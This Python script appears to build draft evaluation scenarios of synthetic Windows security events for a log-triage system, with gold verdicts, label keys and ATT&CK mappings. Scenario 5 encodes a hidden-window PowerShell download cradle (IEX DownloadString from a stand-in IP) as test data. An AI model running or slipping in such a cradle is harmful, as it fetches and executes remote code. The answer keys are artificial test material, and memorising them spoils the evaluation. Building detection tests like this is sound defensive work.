"""Builds the five E2 scenario DRAFTS for independent review (NOT held-out data until reviewed and frozen).

Authored by the AI assistant on 2026-11-27. Never used for prompt or rule tuning. Run with the project venv:
    python evaluation/scenarios/drafts_for_review/build_drafts.py
The script validates every event against the NormalizedEvent schema and checks that the deterministic red-flag and
decoding facts claimed in each justification actually hold (so the justifications cannot silently drift from the data).
"""
from __future__ import annotations

import base64
import hashlib
import json
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT))

from aegis.security.process_analysis import command_features, decode_encoded_command  # noqa: E402
from aegis.security.schemas import NormalizedEvent  # noqa: E402

PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CCM = r"C:\Windows\CCM\CcmExec.exe"


def b64ps(s: str) -> str:
    return base64.b64encode(s.encode("utf-16-le")).decode()


def ev(ds: str, n: int, ts: str, **kw) -> dict:
    e = {"event_uid": f"{ds}:{n}", "dataset": ds, "record_ref": f"{ds}.jsonl#{n}", "timestamp": ts, **kw}
    NormalizedEvent.model_validate(e)
    return e


S = []

# 1 ------------------------------------------------------------------ brute force + success (malicious)
ds = "draft01_bruteforce_success"
evs = [ev(ds, i + 1, f"2026-03-14T02:1{i // 6}:{(i * 9) % 60:02d}Z", event_id=4625, hostname="srv07", username="backupadmin",
          source_ip="203.0.113.88", provider="Microsoft-Windows-Security-Auditing", channel="Security", category="auth_failure",
          metadata={"LogonType": 10, "Status": "0xC000006A"}) for i in range(12)]
evs.append(ev(ds, 13, "2026-03-14T02:13:40Z", event_id=4624, hostname="srv07", username="backupadmin", source_ip="203.0.113.88",
              provider="Microsoft-Windows-Security-Auditing", channel="Security", category="auth_success", metadata={"LogonType": 10}))
evs.append(ev(ds, 14, "2026-03-14T02:13:41Z", event_id=4672, hostname="srv07", username="backupadmin",
              provider="Microsoft-Windows-Security-Auditing", channel="Security", category="privilege_assigned",
              metadata={"PrivilegeList": "SeDebugPrivilege SeBackupPrivilege"}))
S.append({
    "draft_id": ds, "title": "External brute force against an RDP-exposed server followed by a successful logon",
    "gold_verdict": "malicious",
    "event_groups": [
        {"group": "G1", "event_uids": [e["event_uid"] for e in evs[:12]], "summary": "12x 4625 (bad password) from 203.0.113.88, RDP",
         "expected_labels": ["brute_force_authentication"], "acceptable_labels": ["brute_force_authentication"]},
        {"group": "G2", "event_uids": [f"{ds}:13"], "summary": "4624 success for the same account from the same source",
         "expected_labels": ["brute_force_authentication"], "acceptable_labels": ["brute_force_authentication", "insufficient_information"],
         "incorrect_labels_note": "normal_user_activity is wrong in context (success from the brute-forcing source)"},
        {"group": "G3", "event_uids": [f"{ds}:14"], "summary": "4672 special privileges assigned to the new session",
         "expected_labels": ["insufficient_information"], "acceptable_labels": ["insufficient_information", "unknown_behaviour", "normal_user_activity"],
         "incorrect_labels_note": "account_privilege_change is wrong: 4672 records privileges of an admin logon, not a change"}],
    "expected_supported_mappings": [{"label": "brute_force_authentication", "technique": "T1110", "rule": ">=10 auth failures, one account+source, <=10 min"}],
    "expected_red_flags": [],
    "evidence_refs": [f"{ds}:{i}" for i in range(1, 14)],
    "aggregation_path": "rule 1 (supported strong label) -> rule 4 (no benign evidence) -> malicious",
    "justification": ("12 failed logons in ~2 minutes for one account from one external (TEST-NET-3) address, followed by a successful "
                      "logon from that same address, is the canonical password-guessing pattern (ATT&CK T1110). The success means the "
                      "attempt likely worked; the 4672 shows the session is privileged. No benign context is present."),
    "open_questions_for_reviewer": ["Should the gold verdict distinguish 'attempted' from 'successful' compromise? (taxonomy has one label)",
                                    "Is LogonType 10 (RDP) enough context, or should an RDP-exposure event be added?"],
    "events": evs})

# 2 ------------------------------------------------------------------ approved SCCM admin activity (benign)
ds = "draft02_sccm_approved"
cmd2 = "powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand " + b64ps("Get-CimInstance Win32_Product | Select-Object Name,Version")
evs = [
    ev(ds, 1, "2026-03-16T09:00:00Z", hostname="adm05", provider="ITSM", category="change_record",
       metadata={"change_id": "CHG-2291", "status": "approved", "window_start": "2026-03-16T08:00:00Z",
                 "window_end": "2026-03-16T12:00:00Z", "scope_hosts": ["adm05"], "description": "SCCM software inventory run"}),
    ev(ds, 2, "2026-03-16T09:14:03Z", event_id=1, hostname="adm05", username="NT AUTHORITY\\SYSTEM", process_name=PS, process_id=7120,
       parent_process=CCM, parent_process_id=2304, command_line=cmd2, provider="Microsoft-Windows-Sysmon", category="process_creation"),
    ev(ds, 3, "2026-03-16T09:14:05Z", event_id=3, hostname="adm05", username="NT AUTHORITY\\SYSTEM", process_name=CCM, process_id=2304,
       dest_ip="10.20.0.5", dest_port=443, provider="Microsoft-Windows-Sysmon", category="network_connection",
       metadata={"dest_hostname": "sccm01.corp.example"}),
]
f2 = command_features(cmd2)
assert f2.encoded_command and not f2.download_cradle and not f2.hidden_window and decode_encoded_command(cmd2).startswith("Get-CimInstance")
S.append({
    "draft_id": ds, "title": "Approved SCCM inventory script (encoded PowerShell under CcmExec, change ticket in window)",
    "gold_verdict": "benign",
    "event_groups": [
        {"group": "G1", "event_uids": [f"{ds}:1"], "summary": "approved change CHG-2291 covering adm05 08:00-12:00",
         "expected_labels": ["sanctioned_admin_activity"], "acceptable_labels": ["sanctioned_admin_activity", "insufficient_information"]},
        {"group": "G2", "event_uids": [f"{ds}:2"], "summary": "PowerShell -EncodedCommand (decodes to Get-CimInstance Win32_Product) under CcmExec",
         "expected_labels": ["sanctioned_admin_activity"],
         "acceptable_labels": ["sanctioned_admin_activity", "obfuscated_command", "command_interpreter_execution"],
         "incorrect_labels_note": "ingress_tool_transfer / credential_dumping are wrong (no download, no credential access)"},
        {"group": "G3", "event_uids": [f"{ds}:3"], "summary": "CcmExec -> internal SCCM server 10.20.0.5:443",
         "expected_labels": ["sanctioned_admin_activity"], "acceptable_labels": ["sanctioned_admin_activity", "trusted_signed_software", "normal_user_activity"]}],
    "expected_supported_mappings": [],
    "expected_red_flags": [],
    "evidence_refs": [f"{ds}:1", f"{ds}:2", f"{ds}:3"],
    "aggregation_path": ("if G2 is labelled obfuscated_command/command_interpreter_execution: rule 0 (management-agent parent + change record "
                         "covering host/time + no red flag on G2) -> explained -> rule 5 -> benign; if labelled sanctioned_admin_activity: rule 5 -> benign"),
    "justification": ("Encoded PowerShell is common in SCCM-delivered scripts. Here the parent is the SCCM client, the decoded command is a "
                      "read-only software inventory query, there is no download, hidden window or public destination, the only network "
                      "connection is the agent talking to the internal SCCM server, and an approved change covers the host and time."),
    "open_questions_for_reviewer": ["-ExecutionPolicy Bypass is present (common in SCCM). Should it be a red flag? (currently not)",
                                    "Is a change record a realistic normalized 'event' in your environment, or should it be external context?"],
    "events": evs})

# 3 ------------------------------------------------------------------ suspicious PowerShell, insufficient evidence
ds = "draft03_ps_insufficient"
full = b64ps("$s='" + "A" * 60 + "'; Write-Output $s")
cmd3 = "powershell.exe -NoProfile -EncodedCommand " + full[:57]   # truncated by the log pipeline (odd UTF-16 length)
evs = [
    ev(ds, 1, "2026-03-18T15:42:10Z", event_id=4688, hostname="ws31", username="CORP\\mlee", process_name=PS, process_id=9012,
       parent_process=r"C:\Windows\explorer.exe", parent_process_id=4410, command_line=cmd3,
       provider="Microsoft-Windows-Security-Auditing", channel="Security", category="process_creation",
       metadata={"CommandLineTruncated": True}),
    ev(ds, 2, "2026-03-18T15:42:10Z", hostname="ws31", provider="AEGIS-collector", category="telemetry_gap",
       metadata={"note": "no network, file or Sysmon telemetry is collected for ws31 (legacy build)"}),
]
f3 = command_features(cmd3)
assert f3.encoded_command and decode_encoded_command(cmd3) is None and not f3.hidden_window and not f3.download_cradle
S.append({
    "draft_id": ds, "title": "User-launched encoded PowerShell with a truncated, undecodable payload and no other telemetry",
    "gold_verdict": "insufficient_evidence",
    "event_groups": [
        {"group": "G1", "event_uids": [f"{ds}:1"], "summary": "explorer.exe -> powershell -NoProfile -EncodedCommand <truncated>",
         "expected_labels": ["obfuscated_command"], "acceptable_labels": ["obfuscated_command", "command_interpreter_execution", "insufficient_information"],
         "incorrect_labels_note": "ingress_tool_transfer is unsupported (payload unreadable, no network data); normal_user_activity is unsupported"},
        {"group": "G2", "event_uids": [f"{ds}:2"], "summary": "telemetry gap: no network/file/Sysmon data for this host",
         "expected_labels": ["insufficient_information"], "acceptable_labels": ["insufficient_information", "unknown_behaviour"]}],
    "expected_supported_mappings": [{"label": "obfuscated_command", "technique": "T1027", "rule": "encoded command present", "tier": "suspicious"}],
    "expected_red_flags": [],
    "evidence_refs": [f"{ds}:1", f"{ds}:2"],
    "aggregation_path": "one supported suspicious label, no second indicator, no red flag, no benign corroboration -> rule 6 -> insufficient_evidence",
    "justification": ("Encoded PowerShell launched interactively is suspicious but not conclusive: the payload cannot be decoded (truncated), "
                      "there is no hidden window or download indicator, and the host has no network or file telemetry to confirm or refute "
                      "follow-on activity. The correct outcome is to abstain and request more data, not to call it malicious or benign."),
    "open_questions_for_reviewer": ["Would your SOC escalate this as 'suspicious, needs triage' rather than 'insufficient'? (no such verdict class)"],
    "events": evs})

# 4 ------------------------------------------------------------------ conflicting admin vs network evidence
ds = "draft04_conflicting_admin_network"
agent = r"C:\Program Files\BackupVendor\bvagent.exe"
evs = [
    ev(ds, 1, "2026-03-20T01:00:00Z", hostname="srv12", provider="ITSM", category="change_record",
       metadata={"change_id": "CHG-2310", "status": "approved", "window_start": "2026-03-20T00:00:00Z", "window_end": "2026-03-20T04:00:00Z",
                 "scope_hosts": ["srv12"], "description": "Backup agent upgrade to 9.4"}),
    ev(ds, 2, "2026-03-20T01:05:12Z", event_id=1, hostname="srv12", username="NT AUTHORITY\\SYSTEM", process_name=agent, process_id=3320,
       parent_process=r"C:\Windows\System32\services.exe", parent_process_id=712, command_line=f'"{agent}" --sync --profile nightly',
       provider="Microsoft-Windows-Sysmon", category="process_creation",
       metadata={"Signed": True, "SignatureStatus": "Valid", "Publisher": "BackupVendor Ltd"}),
    ev(ds, 3, "2026-03-20T01:05:20Z", event_id=3, hostname="srv12", username="NT AUTHORITY\\SYSTEM", process_name=agent, process_id=3320,
       dest_ip="198.51.100.200", dest_port=8443, provider="Microsoft-Windows-Sysmon", category="network_connection"),
    ev(ds, 4, "2026-03-20T01:06:00Z", hostname="srv12", provider="ThreatIntel", category="threat_intel_match",
       dest_ip="198.51.100.200", metadata={"feed": "community-c2-list", "confidence": "medium", "first_seen": "2026-03-02",
                                           "note": "IP listed as suspected C2; not in BackupVendor's published endpoint list"}),
]
f4 = command_features(evs[1]["command_line"])
assert not f4.encoded_command and not f4.download_cradle and not f4.hidden_window
S.append({
    "draft_id": ds, "title": "Signed, change-approved backup agent connects to a public IP that a threat-intel feed lists as suspected C2",
    "gold_verdict": "conflicting",
    "event_groups": [
        {"group": "G1", "event_uids": [f"{ds}:1"], "summary": "approved change CHG-2310 (backup agent upgrade) covering srv12",
         "expected_labels": ["sanctioned_admin_activity"], "acceptable_labels": ["sanctioned_admin_activity"]},
        {"group": "G2", "event_uids": [f"{ds}:2"], "summary": "validly signed bvagent.exe started by services.exe",
         "expected_labels": ["trusted_signed_software"], "acceptable_labels": ["trusted_signed_software", "sanctioned_admin_activity"]},
        {"group": "G3", "event_uids": [f"{ds}:3"], "summary": "bvagent.exe -> 198.51.100.200:8443 (public)",
         "expected_labels": ["unknown_behaviour"], "acceptable_labels": ["unknown_behaviour", "insufficient_information", "trusted_signed_software"],
         "incorrect_labels_note": "ingress_tool_transfer is unsupported (no download indicator)"},
        {"group": "G4", "event_uids": [f"{ds}:4"], "summary": "threat-intel match: destination listed as suspected C2 (medium confidence)",
         "expected_labels": ["known_malicious_indicator"], "acceptable_labels": ["known_malicious_indicator"]}],
    "expected_supported_mappings": [{"label": "known_malicious_indicator", "technique": None,
                                     "note": "TI match is evidence, not a technique; candidate T1071 (application-layer C2) is NOT supported by these fields"}],
    "expected_red_flags": [],
    "evidence_refs": [f"{ds}:1", f"{ds}:2", f"{ds}:3", f"{ds}:4"],
    "aggregation_path": "rule 1 (supported strong label: known_malicious_indicator) + corroborated benign (change + valid signature), no red flag -> rule 3 -> conflicting",
    "justification": ("Two credible lines of evidence disagree: an approved change and a validly signed vendor binary support legitimate "
                      "activity, while a medium-confidence threat-intel listing and an endpoint outside the vendor's published list support "
                      "possible C2 or supply-chain compromise. Neither side is decisive; an analyst must verify the vendor endpoint."),
    "open_questions_for_reviewer": ["Should a TI match plus an undocumented vendor endpoint be a red flag (which would make this malicious)?",
                                    "Is 'medium' TI confidence the right level to keep this genuinely conflicting?"],
    "events": evs})

# 5 ------------------------------------------------------------------ apparently approved + public download cradle (malicious)
ds = "draft05_approved_public_cradle"
cmd5 = "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand " + b64ps(
    "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/inv.ps1')")
evs = [
    ev(ds, 1, "2026-03-22T10:00:00Z", hostname="ws44", provider="ITSM", category="change_record",
       metadata={"change_id": "CHG-2335", "status": "approved", "window_start": "2026-03-22T09:00:00Z", "window_end": "2026-03-22T13:00:00Z",
                 "scope_hosts": ["ws44"], "description": "SCCM inventory script rollout"}),
    ev(ds, 2, "2026-03-22T10:21:07Z", event_id=1, hostname="ws44", username="NT AUTHORITY\\SYSTEM", process_name=PS, process_id=6602,
       parent_process=CCM, parent_process_id=2210, command_line=cmd5, provider="Microsoft-Windows-Sysmon", category="process_creation"),
    ev(ds, 3, "2026-03-22T10:21:09Z", event_id=3, hostname="ws44", username="NT AUTHORITY\\SYSTEM", process_name=PS, process_id=6602,
       dest_ip="198.51.100.23", dest_port=80, provider="Microsoft-Windows-Sysmon", category="network_connection"),
    ev(ds, 4, "2026-03-22T10:21:10Z", event_id=11, hostname="ws44", username="NT AUTHORITY\\SYSTEM", process_name=PS, process_id=6602,
       provider="Microsoft-Windows-Sysmon", category="file_creation", metadata={"TargetFilename": r"C:\Users\Public\inv.ps1"}),
]
f5 = command_features(cmd5)
assert f5.encoded_command and f5.download_cradle and f5.hidden_window
S.append({
    "draft_id": ds, "title": "Change-approved SCCM rollout, but the script downloads from a public IP with a hidden window",
    "gold_verdict": "malicious",
    "event_groups": [
        {"group": "G1", "event_uids": [f"{ds}:1"], "summary": "approved change CHG-2335 covering ws44 09:00-13:00",
         "expected_labels": ["sanctioned_admin_activity"], "acceptable_labels": ["sanctioned_admin_activity"]},
        {"group": "G2", "event_uids": [f"{ds}:2"], "summary": "CcmExec -> powershell -WindowStyle Hidden -EncodedCommand (decodes to IEX DownloadString http://198.51.100.23/inv.ps1)",
         "expected_labels": ["ingress_tool_transfer", "obfuscated_command"],
         "acceptable_labels": ["ingress_tool_transfer", "obfuscated_command", "command_interpreter_execution"],
         "incorrect_labels_note": "sanctioned_admin_activity is wrong for this group (red flags present); rule 0 cannot explain it"},
        {"group": "G3", "event_uids": [f"{ds}:3"], "summary": "powershell -> 198.51.100.23:80 (public)",
         "expected_labels": ["ingress_tool_transfer"], "acceptable_labels": ["ingress_tool_transfer", "unknown_behaviour"]},
        {"group": "G4", "event_uids": [f"{ds}:4"], "summary": r"powershell writes C:\Users\Public\inv.ps1",
         "expected_labels": ["ingress_tool_transfer"], "acceptable_labels": ["ingress_tool_transfer", "unknown_behaviour"]}],
    "expected_supported_mappings": [{"label": "ingress_tool_transfer", "technique": "T1105",
                                     "rule": "download indicator in decoded command + network connection + file write"},
                                    {"label": "obfuscated_command", "technique": "T1027", "rule": "encoded command present", "tier": "suspicious"}],
    "expected_red_flags": ["download cradle (decoded)", "hidden window", "public destination after encoded command",
                           r"script written to user-writable path C:\Users\Public"],
    "evidence_refs": [f"{ds}:2", f"{ds}:3", f"{ds}:4"],
    "aggregation_path": "rule 1 (supported strong: ingress_tool_transfer) + red flags -> rule 2 -> malicious despite approved change",
    "justification": ("The change ticket and SCCM parent make this look sanctioned, but legitimate SCCM content is delivered from the "
                      "SCCM distribution point, not fetched with IEX/DownloadString from a public address, in a hidden window, into "
                      r"C:\Users\Public. These red flags override the plausible benign explanation (possible abuse of SCCM or a compromised package)."),
    "open_questions_for_reviewer": ["Is 'malicious' right, or would you prefer 'conflicting' when an approved change covers the activity?"],
    "events": evs})

out = {"status": "DRAFT_FOR_INDEPENDENT_REVIEW", "not_held_out_until": "reviewed and frozen with a recorded hash",
       "authored_by": "AI assistant (Claude), 2026-11-27", "use_restrictions": "never used for prompt, taxonomy or aggregation tuning",
       "schema": "events are aegis.security.schemas.NormalizedEvent dicts; groups are the deterministic classification units",
       "note_on_similarity": ("drafts 2 and 5 intentionally resemble dev items (SCCM benign, SCCM red flag) because the review asked to "
                              "retain those cases; hosts, commands, IPs and context differ"),
       "scenarios": S}
p = Path(__file__).with_name("qwen_roles_drafts_v0.json")
p.write_text(json.dumps(out, indent=1), encoding="utf-8")
print(p, "sha256:", hashlib.sha256(p.read_bytes()).hexdigest()[:16], "scenarios:", len(S),
      "events:", sum(len(s["events"]) for s in S), "groups:", sum(len(s["event_groups"]) for s in S))
